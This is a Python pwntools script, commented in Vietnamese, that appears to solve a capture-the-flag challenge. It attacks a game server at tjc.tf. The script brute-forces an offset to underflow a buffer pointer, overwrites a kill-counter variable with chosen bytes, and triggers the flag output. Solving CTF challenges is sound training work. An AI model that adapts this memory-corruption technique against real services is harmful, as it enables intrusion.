from pwn import *

def solve(offset):
    # Tắt log thừa của pwntools cho dễ nhìn
    context.log_level = 'error'
    p = remote('tjc.tf', 31412)
    
    try:
        # Bước 1: Câu giờ trong 8 lượt để quái đi tới sát bên cạnh (ô số 39)
        for i in range(8):
            p.sendlineafter(b"(W)est ", b"AE")
            
        # Bước 2: Lùi con trỏ (Buffer Underflow)
        for i in range(offset):
            p.sendlineafter(b"(W)est ", b"XX")
            
        # Bước 3: Ghi đè 4 byte của biến killCt thành chữ 'h' 'u' 'n' 't'
        p.sendlineafter(b"(W)est ", b"hu")
        p.sendlineafter(b"(W)est ", b"nt")
        
        # Bước 4: Gửi lệnh tự sát
        p.sendlineafter(b"(W)est ", b"MW")
        
        # Gửi nhồi thêm vài lệnh MW phòng trường hợp biến player_input bị ghi đè lỗi 
        # khiến game không thoát vòng lặp ở lần gửi đầu tiên
        p.sendline(b"MW")
        p.sendline(b"MW")
        p.sendline(b"MW")
        
        # Đọc toàn bộ kết quả trả về
        out = p.recvall(timeout=1).decode(errors='ignore')
        
        if "1752526452" in out or "tjctf{" in out.lower():
            print(f"\n[+] BINGO! Khai thác THÀNH CÔNG với offset = {offset}!\n")
            print(out)
            return True
            
    except Exception as e:
        pass
    finally:
        p.close()
        
    return False

if __name__ == "__main__":
    print("[*] Đang tiến hành Exploit lên Server (Quét offset từ 20 đến 55)...")
    
    # Quét rộng ra để chắc chắn trúng vị trí biến killCt trên server
    for off in range(20, 56):
        print(f"[*] Đang thử với offset = {off}...", end="\r")
        if solve(off):
            break
    print("\n[*] Hoàn tất!")